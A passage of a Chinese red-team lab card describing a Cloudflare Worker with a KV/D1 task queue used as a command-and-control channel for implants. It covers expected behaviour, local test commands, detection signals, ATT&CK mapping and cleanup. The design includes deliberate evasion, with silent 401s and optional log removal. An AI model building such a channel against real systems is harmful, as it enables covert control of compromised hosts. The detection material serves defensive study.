3. **D1 正常轮询**：有 `result` 时 `stmts` 依次为结果 `INSERT ... ON CONFLICT`、对应 `leased` 行置 `done` 的 `UPDATE`、末尾的原子租约 `UPDATE ... RETURNING id,payload`；无 `result` 时 `stmts` 只有租约语句。统一一次 `env.DB.batch(stmts)` 提交。租到行返回 200 `{"id":"...","payload":"..."}` 和 `task.leased` 日志；`results` 为空返回 204 空体和 `poll.empty` 日志。
4. **KV 正常轮询**：有 `result` 先 `put("r:"+task_id, JSON, { expirationTtl: taskTtl })`；再 `get("q:"+implant_id, "json")`，剔除已完成 `task_id` 后把队首移到队尾并写回数组，返回 200 `{id, payload}`；队列空时返回 204（仅在原键存在或有结果处理时写回 `"[]"`）。

| 场景 | Worker 预期行为与失败分支 | HTTP 状态 / D02 `rc` / 短码与日志 |
| --- | --- | --- |
| 鉴权头缺失、`Basic ...`、Bearer 令牌错误 | 立即返回空体 401；不读请求体、不访问 KV/D1、**不写任何 `console` 日志** | HTTP 401，`Cache-Control: no-store`；平台边缘日志仍可见 401 |
| `GET`/`HEAD`/`OPTIONS`/`PUT` 请求 `<URI_PREFIX>`，或 `POST` 到其他路径 | 在鉴权前返回 `E_NOT_FOUND` JSON 错误体，不查存储 | HTTP 404，`rc=1`，`E_NOT_FOUND`；`request.rejected` |
| `Content-Type: text/plain`、缺失或 `application/octet-stream` | 鉴权通过后拒绝解析体 | HTTP 400，`rc=3`，`E_TYPE`；`request.rejected` |
| `Content-Length > 65536` 或流式累计字节超 65536 | 前者不读流直接拒；后者 `reader.cancel()` 后拒绝 | HTTP 413，`rc=3`，`E_FRAME`；WARN `request.rejected` |
| 空体、UTF-8 BOM、非 UTF-8 字节、坏 JSON、`[]`/`null`/数字顶层 | 统一按 D02 `E_JSON` 拒绝，响应不含解析器原始报错片段 | HTTP 400，`rc=3`，`E_JSON`；`request.rejected` |
| `implant_id` 短于 8 位、含空格/冒号/点，或 `result` 缺合法 `task_id`/`output` | 按字段错误拒绝，日志 `msg` 用固定文案不回显非法输入 | HTTP 400，`rc=1`，`E_ARG`；`request.rejected` |
| D1 同 `implant_id` 有 2 条 `pending` 任务（插入顺序与 `created_at` 顺序相反） | 租约子查询 `ORDER BY created_at LIMIT 1` 先租最早创建行，状态变 `leased` 并写毫秒 `lease_until`；下一请求租剩余行；再次轮询无 `pending` | 200 → 200 → 204（204 空体、`no-store`、`poll.empty`） |
| 客户端领走 D1 任务后崩溃或超过 `lease_until` | 行停留在 `status='leased'`；清单给定的租约 SQL **只选 `status='pending'`**，不会自动把过期 `leased` 重新租出 | 该任务对后续 `poll` 不再出现；需操作者按 `lease_until` 重置为 `pending`（见「清理与回滚」） |
| 同一 `result` 重复回传（如首次 200 丢失后客户端重试） | `INSERT ... ON CONFLICT(task_id) DO UPDATE` 幂等覆盖结果行并更新 `created_at`；任务行只在仍为 `leased` 时置 `done`，不会报错 500 | 仍正常租下一任务或 204 |
| 迟到结果（任务租约已过期或被重新置为 `pending` 后，旧结果才到） | 结果仍先写 `results`（payload 记录最新回报内容），但 `MARK_DONE_SQL` 的 `WHERE status='leased'` 不改当前非 `leased` 行状态 | 200 或 204；防守/运营侧注意 `results` 与任务当前状态可能反映不同轮次 |
| `env.DB.batch` 中途失败（如未执行迁移表不存在、SQL 约束冲突、存储服务异常） | 整个 `batch` 事务回滚（结果不半写、任务不半改），Worker `catch` 只记异常类型名不回显 `message` | HTTP 503，`rc=2`，`E_INTERNAL`，`Retry-After: 5`；ERROR `worker.backend_error`（`err` 形如 `E_INTERNAL: backend Error`） |
| KV 队列 `[A, B]` 单消费者连续轮询 | 第 1 次返回 A 并把队列写成 `[B, A]`；第 2 次返回 B 并写成 `[A, B]`（round-robin 轮转）；`q:` 键无 TTL | 200；日志 `task.leased` 带 `kv_ops=2` |
| KV 回报 A 的结果 | 先 `put("r:A", ..., { expirationTtl: taskTtl })`，再从 `q:` 剔除 A，剩余非空则轮转并返回下一项；若剔除后为空则写 `"[]"` 并 204 | 有剩余任务 200（`kv_ops=3`），否则 204（`kv_ops=2`） |
| KV 多消费者并发或边缘缓存旧快照 | 两个请求同时 `get` 同一数组后各自修改再 `put`，后写覆盖先写（lost update）；或拿到默认 `cacheTtl` 缓存旧数组，导致已剔除任务再次出现、重复下发或队列顺序回退 | HTTP 仍可能都是 200/204，不报错但状态被覆盖——这是最终一致 + 单消费者架构的固有边界，不是 SQL 事务失败 |
| KV `TASK_TTL` 配成 `<60`（如 30）或 `LEASE_SEC` 越界 | `validateEnv` 失败闭锁，KV/D1 均未访问 | HTTP 503，`rc=2`，`E_INTERNAL`；ERROR `worker.config_invalid` |
| 请求携带合法令牌且 `result` 通过校验，但操作者在 `q:` 中塞入非对象元素 | `isValidTaskItem` 过滤掉结构非法项；若剩余为空按空队列返回 204 | 200 或 204；畸形项在下一次写回 `q:` 时被清除 |

`selftest.mjs` 侧：在 Node.js 20+ 与 `worker.js` 同目录下运行 `node selftest.mjs`（默认即自检，等价 `--selftest`），预期 `stdout` 恰好输出以下 4 行，退出码为 0，`stderr` 为每行可被 `jq -c .` 解析的 D02 JSON Lines 且 `selftest.ok` 记录 `rc=0`（以下为作者按代码推导的预期输出，写卡时未实机执行）：

```text
self-check: d1 branch ok
self-check: kv branch ok
self-check: config rules ok
self-check ok
```

| 自检输入或环境 | 自检脚本行为 | 退出码与短码 |
| --- | --- | --- |
| `--help` | 打印用法到 stdout，不读配置、不读 `worker.js` | 0（`E_OK`） |
| 默认 / `--selftest` 且全部断言成立 | 跑完 D1 负向/租约/批提交/回滚、KV 轮转/TTL/异常与配置合并检查，打印上述 4 行 | 0（`E_OK`，末事件 `selftest.ok`） |
| 传 `--channel-token`、`--task-ttl 30s`、未知参数、缺参数值、显式 `--config` 不存在 | 在启动套件前或读取配置时中止，`stderr` 写 `fatal` | 1（`E_ARG`） |
| 配置 JSON 语法错、含 BOM、非 UTF-8、顶层非对象、超 1 MiB | 文件层解析拒绝，`stderr` 写 `fatal` | 3（`E_JSON`） |
| 配置字段类型错误（如 JSON `task_ttl` 为布尔/对象）或任一业务断言失败（例如 401 捕获到日志、D1 回滚不一致、KV 轮转顺序错） | 类型错误在合并层中止；断言失败在套件中中止并写 `fatal`（`E_VERIFY: assert failed: ...`） | 3（`E_VERIFY`） |
| 配置文件读取权限被拒（`EACCES`/`EPERM`） | 文件层捕获权限错误码并写 `fatal` | 4（`E_PERM`） |
| 其他未预期异常（如语法损坏导致模块加载异常且非受控类） | 兜底 `fatal` 且不拼接异常 `message` | 2（`E_INTERNAL`） |

在隔离靶场本地做真实 Workers/SQLite 运行时联调（不需要把 Worker 发布到公网）：先把 `wrangler.toml` 中 `<CLOUDFLARE_ACCOUNT_ID>`、`<KV_NAMESPACE_ID>`、`<D1_DATABASE_ID>` 换成对应格式的测试值（`--local` 模式不访问远端资源），再按以下步骤在临时实验目录操作（把 `<CHANNEL_TOKEN>` 换成你自己生成的 16 位以上测试随机串，仅放在当前 shell 环境变量与本地未入库的 `.dev.vars` 中）：

```bash
# 1) 应用 D1 本地迁移建表（写入 .wrangler/state，不触远端 D1）
wrangler d1 migrations apply DB --local

# 2) 写入本地 D1 测试任务与本地 KV 测试队列（--local 只改本机模拟存储）
# 1735000000000 为示意 epoch 毫秒；id 为 16 位小写十六进制。
wrangler d1 execute DB --local --command "INSERT INTO tasks (id, implant_id, payload, status, lease_until, created_at) VALUES ('0f1e2d3c4b5a6978', 'lab-implant-01', 'lab-echo-d1', 'pending', NULL, 1735000000000);"
wrangler kv key put --binding TASKS --local "q:lab-implant-01" '[{"id":"1111111111111111","payload":"lab-echo-kv"}]'

# 3) 本地 secret 放进 .dev.vars（不提交），以 D1 分支启动本地 dev（默认监听 127.0.0.1:8787）
printf 'CHANNEL_TOKEN=%s\n' "$CSKF_CHANNEL_TOKEN" > .dev.vars
# 确认 wrangler.toml [vars] 中 URI_PREFIX="/api/v1"、BACKEND="d1"（测 KV 分支改为 "kv"）
wrangler dev --local --port 8787

# 另开终端测试（请求指向本机回环 127.0.0.1:8787；$CSKF_CHANNEL_TOKEN 为当前 shell 测试值）：
# 无令牌 -> 401 空体，dev 控制台无 request.rejected/业务日志输出
curl -sS -i -X POST "http://127.0.0.1:8787/api/v1" -H "Content-Type: application/json" --data '{"implant_id":"lab-implant-01"}'
# 带测试令牌 -> 首次 200 JSON 任务，第二次（无更多 pending）204 空体且带 Cache-Control: no-store
curl -sS -i -X POST "http://127.0.0.1:8787/api/v1" -H "Authorization: Bearer $CSKF_CHANNEL_TOKEN" -H "Content-Type: application/json" --data '{"implant_id":"lab-implant-01"}'
```
条件：上述联调命令只在隔离实验终端与本地 `wrangler dev --local` 下使用；`$CSKF_CHANNEL_TOKEN` 须由操作者先在当前 shell 设为合成的本地测试串（16–256 位白名单字符），`.dev.vars` 权限限当前用户可读，测完立即按「清理与回滚」删除。
检测/噪声：`--local` 模式下的 KV、D1 读写全部落在本机 `.wrangler/state` 文件与回环 8787 端口上，不连接 Cloudflare 生产存储；`wrangler dev` 本地控制台打印的访问日志与 `console.log` 行可用于对照 401 无应用日志而 200/204 有 `cfwkvd1` 日志的现象。

## 对应检测观测

以下观测点按 R-C2X-123 需求行、Cloudflare 公开的 Workers Analytics / Workers Logs / Logpush / KV / D1 指标口径与库内 [C2流量与协议特征/检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计、隔离、可停止性与检测关联](../../控制通道审计隔离与停止条件.md) 整理；本卡为 `文档核对`，未在 Cloudflare 账号实际开启 Logpush 或采集指标，字段名与数据集可用性随套餐、Logpush 数据集版本和控制台更新变化，规则名与阈值**写卡时回填**。

### Cloudflare 侧 HTTP 与 Workers 运行时观测

- **Worker Analytics / 指标与 Workers Trace Events**：关注脚本名（本卡 `cskf-lab-worker-kv-d1`）、请求量、错误率与 `Outcome` 分布（`ok`、`exception`、`exceededCpu`、`canceled` 等）、CPU 时间（`CPUTimeMs`/`cpuTime` 口径）、墙钟耗时（`WallTimeMs`/`wallTime`）与子请求计数。本卡 Worker 只做 JSON 解析、两次 SHA-256 和 KV/D1 绑定调用，正常单次请求 CPU 时间低、墙钟时间主要取决于 KV/D1 响应延迟；若出现 `exceededCpu` 或 CPU 时间尖峰，可能是超大正则/畸形输入放大计算、平台负载异常或被塞入额外计算逻辑。`Outcome=exception` 在本卡代码里应很少见（业务与存储异常都已在内部 `catch` 归 503），若 `exception` 比例升高说明发生了代码未预期错误或运行时层失败。
- **Zone 边缘 HTTP 请求日志（Logpush `http_requests` 数据集）**：路径维度看 `ClientRequestHost`（自有测试域或 `workers.dev` 子域）与 `ClientRequestPath` 是否集中在单一固定路径 `<URI_PREFIX>`；方法固定 `POST`；状态维度看 `EdgeResponseStatus` 的 `401`/`204`/`200`/`400`/`404`/`413`/`503` 分布；Worker 直接返回响应、无回源时 `OriginResponseStatus` 通常为空/0（这是无源 Worker 的正常形态，**不要**误判为回源故障）。字节维度看 `ClientRequestBytes`（或对应请求体字节字段，以数据集 schema 为准）与 `EdgeResponseBytes`，关联字段用 `RayID`、`ClientIP`、`EdgeStartTimestamp`、`UserAgent`。同时注意：启用路由 `<FRONT_ZONE>/<URI_PREFIX>*` 类的精确路由与 Worker 内 `pathname === URI_PREFIX` 是两层过滤——若路由写的是 `lab.test/*` 而请求打到同域其他路径且路由通配命中，也会进 Worker 后拿 404。
- **401/204/200 比例与应用日志反差（本卡最典型的检测抓手）**：正常单客户端空闲期，无任务返回 204，因此 **204 占比通常远高于 200**，200 与任务下发/结果回传窗口对应；有 `result` 的回报轮询往往一次请求同时写结果并取下一任务，使「带较大请求体的 200」与结果存储写入对齐。异常形态：
  - 大量 **401**（扫描、令牌爆破、令牌轮换后客户端未同步）在边缘 HTTP 日志与 Workers 请求计数中急剧上升，但在 Workers Logs / `console` 应用日志里**完全看不到对应的失败行**（本卡 401 刻意零应用日志）——`高边缘 401 量 + 零/极低鉴权失败应用日志` 是识别此类静默鉴权端点的强特征，也说明防守方不能只靠 Worker `console` 日志做告警。
  - 持续 **204 固定周期空轮询**（如每 30–60 秒或固定间隔一次，夜间与周末仍持续，请求体固定 ~25 字节，响应 0 字节）符合心跳特征；与业务 API 的区别在于路径固定、无浏览器特征或 UA 长期单一、请求体为极简 JSON 且不带 Cookie/会话跳转。
  - `400`/`404`/`413` 混杂爆发通常代表客户端协议实现不匹配、探测者枚举方法/路径或测试畸形报文，而非本卡正常客户端行为（正常客户端只会收到 200/204 和极少量因重传/后端故障的 503）。
- **Workers Logs 与 Logpush 中的自产日志及凭据泄漏风险**：若开启 Workers Logs 或 Workers Trace Events Logpush，可检索 `component = "cfwkvd1"` 的 JSON 行（`task.leased`、`result.stored`、`poll.empty`、`request.rejected`、`worker.backend_error`），字段含 `backend`、`status`、`kv_ops` 与 `bytes`。但要注意两点：① 真实攻击者部署同类 Worker 时可删掉全部 `console.log`，此时业务日志为空而流量照常运行；② Workers Trace Events 的 `Logs` 会收集 `console` 输出，若请求事件详情/请求头被完整记录（取决于日志配置与版本），`Authorization: Bearer` 头可能随之进入日志后端——**防守方开启此类日志或导出证据时应做字段最小化与 `Authorization` 脱敏，严禁把含真实 Bearer 头的原始日志直接入库或提交公开仓库**。库内脱敏原则可参照 [访问日志脱敏与审计](../重定向器/访问日志脱敏与审计.md)。
- **来源 IP / ASN 突变**：Cloudflare 边缘日志中的 `ClientIP` 与 ASN/地理信息反映真实到达边缘的来源。正常隔离靶场单客户端（或少量固定测试主机）的来源 IP/ASN 集合小且稳定；若同一 `<URI_PREFIX>` 上的合法 200/204 轮询突然从数十个不同 ASN（住宅代理、移动网络、云主机混用）或跨国 IP 发起，且各自携带同一 `<implant_id>` 或不同猜测 ID，提示令牌共享扩散、代理池轮换或多客户端共用同一身份。反之若全部请求来自同一云厂商 ASN 且 UA 非浏览器、周期严格，也属于需要结合出口代理与主机进程进一步排查的形态。注意：经企业代理访问的边缘请求看到的是代理出口 IP；Worker 内部网络无法看到客户端原始 IP 除非读 `CF-Connecting-IP` 头（本卡代码刻意不读取、不记录该头）。

### KV、D1 数据面指标与结果留存观测

- **D1 查询次数、错误与写入行数**：在 D1 指标/分析接口中关注查询次数（`queries`/`queryCount` 口径）、读写行数（`rowsRead`/`rowsWritten` 类指标）、查询错误数与延迟。换算关系（假设队列预置规模正常）：无结果的 `poll` 每次 Worker 请求 = **1 次 `env.DB.batch` 绑定调用、1 条租约 SQL**；带 `result` 的 `poll` = **1 次 `env.DB.batch`、3 条 SQL**（结果 `INSERT`、任务 `UPDATE ... done`、租约 `UPDATE`）。因此 D1 SQL 查询速率约等于请求速率到其 3 倍之间，且写入行数随 `results` 插入和 `leased`/`done` 状态翻转增长。若 D1 查询错误率骤升且边缘 `503` 同步上升，常见原因是迁移未建表、schema 被改坏、约束冲突或数据库可用性异常；若看到 `UPDATE` 租约后 `leased` 行积压越来越多而 `done` 不增长，对应「客户端领任务后崩溃/失联或回报结果被丢弃」的异常断链。
- **KV 操作量与读放/写放比例**：在 KV 指标中关注 `get`/`put` 等操作次数、错误数与操作延迟。纯 KV 轮询每次队列非空时产生约 **1 `get` + 1 `put`**，带结果轮询约 **2 `put` + 1 `get`**，键不存在的空队列约 **1 `get` + 0 `put`**。与 D1 分支「空轮询只读不写」不同，KV 轮转在队列非空时**每次轮询都有 `put` 写操作**——稳定的周期性 KV 写操作流是 KV 型队列区别于纯缓存读业务的显著数据面特征。若 `kv` 写冲突或最终一致导致同一任务重复下发，可见任务回报量与队列长度变化不成比例。
- **证据留存差异（取证窗口）**：D1 分支的 `results` 表行与 `tasks` 状态行**持久保存**，除非操作者主动 `DELETE` 或删除数据库，事后审计可直接查库复盘；KV 分支的 `r:<TASK_ID>` 结果键带 `expirationTtl`（`<TASK_TTL>`，最小 60 秒、默认示例 86400 秒）会**到期自动消失**，而 `q:<IMPLANT_ID>` 队列键不带 TTL 会一直残留。因此在 KV 型通道中，事后取证若晚于结果 TTL，结果键已不存在，必须依靠边缘 HTTP 日志、Workers 日志、实时 KV 快照或操作者主动拉取记录还原历史；同时清理残留 `q:` 键需要显式 `delete`，不能假设它们会自动过期。

### 网络侧、Worker 出站与 ATT&CK 映射

- **客户端侧网络与代理/Zeek 观测**：植入体解析并连接的是 Cloudflare 边缘地址（`Host`/TLS SNI 为自有测试域或 `workers.dev` 子域），出站 TCP/443，HTTP 路径固定 `POST <URI_PREFIX>`，带头 `Authorization: Bearer ...` 与 `Content-Type: application/json`。在受控 TLS 终止代理或主机侧网络日志中可见：请求体小且结构单一（无 `result` 时约 25–40 字节；有 `result.output` 时随输出长度变化直至 64 KiB），响应体呈明显双峰——任务时为几十到数百字节 JSON、空闲时为 0 字节（204），周期受客户端 sleep/jitter 控制。在 Zeek 中可结合 `http.log`（`method`、`uri`、`host`、`status_code`、`request_body_len`、`response_body_len`）与 `conn.log`（同目的主机周期性短连接、字节比与持续时间）观察，字段读法见 [Zeek HTTP 请求响应字段](../../../../网络流量/Zeek日志/ZeekHTTP请求响应字段/说明.md) 与 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)（主机侧进程到 Worker 域名的 TCP/443 连接，Sysmon 3）。单纯按目的 IP 封禁 Cloudflare 共享边缘地址会误伤大量正常站点，规则应以域名、路径、周期、请求/响应体大小分布和进程上下文联合判定。
- **Worker 出站到回源或第三方**：本卡 `worker.js` **没有任何外部 `fetch()` 调用**，所以 Worker 子请求只对应 KV/D1 绑定访问，网络外部观测不到 Worker 再去连另一台「回源 C2 服务器」。若在对某个实际 Worker 做流量分析时，发现 Workers Analytics 外部子请求数高、`OriginResponseStatus` 非空（表示 Worker 发起了到源站的请求）、墙钟耗时与回源 RTT 相关，或 DNS/出口流日志中出现从 Cloudflare 网段到某自建后端/第三方 Webhook 的同步连接，说明该 Worker 属于「Worker 转发/回源型」变体（如库内 [Worker 重定向与诱饵回退](../重定向器/Worker重定向与诱饵回退.md) 或中继到外部回源的实现），应把边缘请求日志与后端源站访问日志按 `RayID`/时间/路径关联排查；若发现测试脚本被篡改新增了第三方外联 `fetch`，则是配置/脚本完整性事件的直接信号。
- **管理面与配置变更观测**：Worker 路由、`[vars]` 修改、`wrangler secret put`、D1/KV 绑定变更、D1 迁移与数据库删除都会出现在 Cloudflare 账户 Audit Logs 与对应部署记录中；在靶场应核对审计日志中的操作者身份是否为测试账号预期操作者。临时 API Token 的创建与撤销同样可审计。
- **ATT&CK 回填**：`T1102.002` Web Service: Bidirectional Communication（<https://attack.mitre.org/techniques/T1102/002/>；Web Service 子技术：攻击者利用公开 Web 服务作为双向控制通道，本卡把任务队列与结果库放在 Cloudflare 边缘平台存储中，客户端只与平台端点往返完成上下行）与 `T1071.001` Application Layer Protocol: Web Protocols（<https://attack.mitre.org/techniques/T1071/001/>；命令与控制战术，HTTP(S) `POST` 承载轮询与结果回传）。库内 [C2流量与协议特征/检测映射](../../C2流量与协议特征/检测映射.md) 提供了 HTTP 周期与字段类规则的通用对照思路，未提供针对本 Worker+KV/D1 端点的成品 Sigma 规则；本卡专属 Sigma/Logpush 查询语句与阈值**写卡时回填**，规则语法与字段前提可参考 [Suricata 规则语法与测试导读](../../../../检测响应/网络入侵检测/Suricata官方手册/规则语法与测试导读.md) 及库内 HTTP 访问日志分析文档。

## 清理与回滚

原则：先停客户端与本地 `wrangler dev`，再清数据（KV 队列键 `q:` 不会自动过期，必须显式删），然后删除 secret、Worker、路由和测试存储资源；只删除和修改本次实验自己创建的对象，不对生产账号执行宽泛批量删除。以下命令在含实验 `wrangler.toml` 的临时目录执行；带 `--remote` 的命令会真实改动远端 Cloudflare 测试资源，执行前必须核对 `wrangler.toml` 中账号与资源 ID 确为**测试资源**。

1. **停止本地 dev 与客户端轮询**：在运行 `wrangler dev` 的终端按 `Ctrl+C`；停止测试客户端循环脚本。核对本机端口已释放：Linux `ss -lntp | grep ':8787 '` 无输出，Windows PowerShell `Get-NetTCPConnection -LocalPort 8787 -State Listen -ErrorAction SilentlyContinue` 为空（只结束自己启动的进程，不用宽泛 `pkill -f node`）。
2. **清空本地模拟 KV/D1 数据与状态目录**：
   - 若 `.wrangler` 目录不再需要保留，最干净的方法是确认进程已停后直接删除整个 `.wrangler/`（内含 `--local` 模式的本地 SQLite/D1 数据与模拟 KV 持久化文件）。若想保留目录仅清业务数据，用：
     - `wrangler d1 execute DB --local --command "DELETE FROM results; DELETE FROM tasks;"`
     - `wrangler kv key list --binding TASKS --local --prefix "q:"` 与 `--prefix "r:"` 列出键，再逐个 `wrangler kv key delete --binding TASKS --local "<列出的键>"`（或 `wrangler kv:key delete ...` 兼容写法）删除。
3. **清空远端测试数据或删除测试存储资源**（仅在做过远端测试时执行）：
   - 清空表数据：`wrangler d1 execute DB --remote --command "DELETE FROM results; DELETE FROM tasks;"`，随后用 `SELECT COUNT(*) AS c FROM tasks;` 与 `results` 复验返回 `0`。
   - 清理 KV 键：分别用 `wrangler kv key list --binding TASKS --remote --prefix "q:"` 和 `--prefix "r:"` 列出测试键并用 `wrangler kv key delete --binding TASKS --remote "<键>"` 删除（不要依赖 `r:` 键慢慢等 `<TASK_TTL>` 自然过期）。
   - 若该 D1 库与 KV 命名空间是专为本次实验创建的：可直接删除整个测试数据库 `wrangler d1 delete cskf-lab-worker-kv-d1` 与测试 KV 命名空间（控制台或 `wrangler kv namespace delete`），并核对确认删除的是测试 ID（`<D1_DATABASE_ID>`/`<KV_NAMESPACE_ID>` 对应值）而非其他用途资源。
4. **删除 secret、Worker 与路由**：
   - 删除 secret：`wrangler secret delete CHANNEL_TOKEN`（或在删除 Worker 后其绑定 secret 一并失效，仍在控制台核对 Secrets 列表为空）。若测试令牌曾在本地明文文件或临时 JSON 出现过，同时视为已暴露处理，**不得复用到其他测试**。
   - 删除 Worker：`wrangler delete --name cskf-lab-worker-kv-d1`（非交互确认按 Wrangler 提示执行）；随后在 Cloudflare 控制台 Workers → Routes（或 Workers Routes 页面）核对测试路由（如 `lab.test/*` 替换后的自有域路由）已移除，若曾手动添加 DNS 记录或自定义域入口一并核对回收。
   - 若测试期间创建过临时 Cloudflare API Token 给 Wrangler 使用，在控制台「我的个人资料 → API 令牌」中撤销（Revoke），并用账号 Audit Logs 核对本次实验的 Worker、secret、路由、D1/KV 变更与清理事件闭合。
5. **删除本地敏感临时文件与构建产物**：删除 `.dev.vars`、实验用 `wrangler.toml`（含测试账号/资源 ID 的替换后版本）、临时 `cskf.json`、`wrangler deploy --dry-run --outdir dist` 生成的 `dist/`、重定向 `selftest.mjs` `stderr` 的 `.jsonl` 日志文件、导出的 Logpush/抓包副本（尤其检查是否意外包含 `Authorization` 头）以及还原代码用的临时 `worker.js`、`selftest.mjs`、`migrations/` 副本；检查仓库工作区只保留本卡 Markdown（正式仓库不提交 `.dev.vars`、`dist/`、`.wrangler/`、日志与任何真实凭据）。若 `selftest.mjs` 或 `wrangler` 曾在某目录生成 `node_modules`（例如用 `npm i` 装了 Wrangler），按需删除该临时实验目录。
6. **清理环境变量与关闭观测开关**：只清除当前 shell 中为本卡设置的环境变量——Bash `unset CSKF_CHANNEL_TOKEN CSKF_URI_PREFIX CSKF_IMPLANT_ID CSKF_TASK_TTL CSKF_LEASE_SEC CSKF_BACKEND CSKF_CONFIG CSKF_LOG_LEVEL`（PowerShell 对应 `Remove-Item Env:CSKF_CHANNEL_TOKEN` 等逐项删除），执行后确认 `env | grep '^CSKF_'`（或 `Get-ChildItem Env:CSKF_*`）中无本卡残留项。若曾为实验临时开启 Workers Logs 或 Logpush 任务并担心持续费用，在控制台关闭对应日志推送任务或核对目标存储桶已按预期处理。
7. **复验方法与运行中回滚（测试中途需恢复环境而非结束时）**：
   - 复验远端已清理：对测试域发起一次 `curl -sS -i "https://<自有测试域>/<URI_PREFIX 去掉前导斜杠>"`（仅对自有测试域执行），预期不再返回本 Worker 的 JSON 格式 404/`E_NOT_FOUND` 特征或域名已不解析到本 Worker；控制台 Workers 列表、路由表、Secrets 列表、D1/KV 列表中不再存在测试项。
   - 复验本机已清理：`selftest.mjs` 相关进程已退出，8787 端口无监听，实验目录无 `.dev.vars`/`.wrangler`/`dist`；`node selftest.mjs` 若在纯还原目录重跑（不带任何 `CSKF_*` 环境变量）仍能离线自检通过且不留文件。
   - **测试中途「卡住的 `leased` 任务」回滚**（保留表数据继续测试的场景）：用查询 `SELECT id, implant_id, lease_until FROM tasks WHERE status='leased' AND lease_until < <当前毫秒时间戳>;` 找出已过期租约，再用 `UPDATE tasks SET status='pending', lease_until=NULL WHERE id='<目标任务id>' AND status='leased';` 将其放回待领队列（本地库加 `--local`、远端测试库加 `--remote`），复验 `SELECT` 确认状态已回 `pending` 后重新轮询即可；不需要重置时直接按第 2–3 步清空表数据。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头 7 字段、代码单元分段、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（直接陈述与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符四层注入、JSON Lines 字段与脱敏、退出码 0–4 与 `E_*` 短码一对一 HTTP 映射）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-123 需求行；本次按作者指令只写卡文件，未修改交接表与 README）、[控制通道与远程任务代码卡 README](../README.md)。
- 协议与相邻卡对照：[协议与帧格式约定](../协议与帧格式约定.md)（D03 信封差异说明）、[server/API契约](../server/API契约.md)（D04 路径/状态码对照）、[Worker 重定向与诱饵回退](../重定向器/Worker重定向与诱饵回退.md)（同平台 Worker 模块、Wrangler 与 Logpush 写法参照）、[访问日志脱敏与审计](../重定向器/访问日志脱敏与审计.md)（`Authorization` 脱敏原则）、[Notion 数据库页面轮询](Notion数据库页面轮询.md) 与 [S3 对象与 SQS 队列通道](S3对象与SQS队列通道.md)（同目录云通道测试账号/最小权限/凭据注入与清理口径）。
- 机制与检测资料：[控制通道审计、隔离、可停止性与检测关联](../../控制通道审计隔离与停止条件.md)、[C2流量与协议特征/检测映射](../../C2流量与协议特征/检测映射.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Zeek HTTP 请求响应字段](../../../../网络流量/Zeek日志/ZeekHTTP请求响应字段/说明.md)、[Suricata 规则语法与测试导读](../../../../检测响应/网络入侵检测/Suricata官方手册/规则语法与测试导读.md)。本卡为项目补写，未摘录第三方源码。

### 官方文档与标准（接口语义核对入口，取得日期标注 2026-12-23）

以下列出 Cloudflare 官方文档、SQLite 官方语法页、RFC 与 ATT&CK 页面作为本卡接口与指标语义的核对出处。本卡编写过程未在 Cloudflare 账号执行创建、部署或数据面调用，未对线上日志字段做实测抓样；具体命令选项、指标字段名与套餐配额以本机安装的 Wrangler 3.80+ `--help` 输出及目标账号控制台当前版本文档为准。

| 来源 | URL | 核对内容与适用条件 | 许可 |
| --- | --- | --- | --- |
| Cloudflare Workers：Wrangler Configuration | <https://developers.cloudflare.com/workers/wrangler/configuration/> | `wrangler.toml` 的 `name`/`main`/`account_id`/`compatibility_date`/`workers_dev`/`routes`、`[[kv_namespaces]]` 与 `[[d1_databases]]` 绑定及 `[vars]` | Cloudflare 文档许可（见站点条款，仅作事实引用） |
| Cloudflare Workers：Secrets | <https://developers.cloudflare.com/workers/configuration/secrets/> | `wrangler secret put`/`delete`、secret 加密存储与本地 `.dev.vars` 开发口径；secret 不写 `[vars]` | 同上 |
| Cloudflare Wrangler Commands | <https://developers.cloudflare.com/workers/wrangler/commands/> | `wrangler deploy --dry-run --outdir`、`wrangler dev --local`、`d1 migrations apply`/`execute`、`kv key put/get/list/delete`、`secret` 子命令 | 同上 |
| Cloudflare KV：Read / Write key-value pairs 与 Limits | <https://developers.cloudflare.com/kv/api/read-key-value-pairs/> ；<https://developers.cloudflare.com/kv/api/write-key-value-pairs/> ；<https://developers.cloudflare.com/kv/platform/limits/> | `get(key, "json")` 类型参数与边缘缓存 `cacheTtl` 概念、`put(key, value, { expirationTtl })`（`expirationTtl` 最小 60 秒）、键长上限、最终一致性语义 | 同上 |
| Cloudflare KV 概念入口 | <https://developers.cloudflare.com/kv/> | 全局分布式最终一致键值存储定位与适用场景（适合读多写少/单写者场景） | 同上 |
| Cloudflare D1：Worker API 与 Migrations | <https://developers.cloudflare.com/d1/worker-api/> ；<https://developers.cloudflare.com/d1/reference/migrations/> | `env.DB.prepare().bind()`、`env.DB.batch()` 事务批语义、`migrations_dir` 与 `wrangler d1 migrations apply` 流程 | 同上 |
| Cloudflare Workers：Metrics, Logs, Logpush 与 Limits | <https://developers.cloudflare.com/workers/observability/metrics-and-analytics/> ；<https://developers.cloudflare.com/workers/observability/logs/> ；<https://developers.cloudflare.com/workers/observability/logs/logpush/> ；<https://developers.cloudflare.com/workers/platform/limits/> | 请求量、CPU 时间、Outcome 指标；Workers Logs `console` 采集与 Workers Trace Events Logpush；套餐 CPU/子请求配额 | 同上 |
| Cloudflare Logpush 日志入口 | <https://developers.cloudflare.com/logs/> | 边缘 HTTP 请求（`http_requests`）与 Workers 相关数据集的启用与字段查阅入口 | 同上 |
| SQLite：`RETURNING` clause 与 `UPDATE` | <https://www.sqlite.org/lang_returning.html> ；<https://www.sqlite.org/lang_update.html> | `UPDATE ... WHERE id=(SELECT ...) RETURNING id,payload` 单语句原子更新返回语义（SQLite ≥3.35） | SQLite 为公有领域（Public Domain） |
| Node.js Downloads | <https://nodejs.org/en/download/> | Node.js 20+ 全局 Web API（`Request`/`Response`/`crypto.subtle`）与 `.mjs` ESM 运行基线 | Node.js MIT 许可（仅作环境说明） |
